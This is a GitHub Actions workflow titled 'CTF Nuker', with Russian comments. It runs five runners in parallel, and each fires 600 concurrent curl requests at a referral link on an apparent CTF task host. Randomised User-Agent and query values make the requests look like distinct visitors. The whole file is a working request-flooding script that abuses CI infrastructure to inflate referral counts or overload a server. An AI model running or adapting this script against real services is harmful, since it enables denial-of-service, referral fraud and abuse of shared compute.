name: CTF Nuker
on: [workflow_dispatch]

jobs:
  attack:
    runs-on: ubuntu-latest
    strategy:
      matrix:
        run: [1, 2, 3, 4, 5] # 5 машин одновременно
    steps:
      - name: Fire
        run: |
          # Каждая машина делает 600 запросов. 5 машин * 600 = 3000
          for i in $(seq 1 600); do
            curl -s -o /dev/null -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/$RANDOM" "https://a-lot-2e9406dfe699.tasks.sibforce.tech/ref/YKbpdXHCugZF6h4M?r=$RANDOM" &
          done
          wait
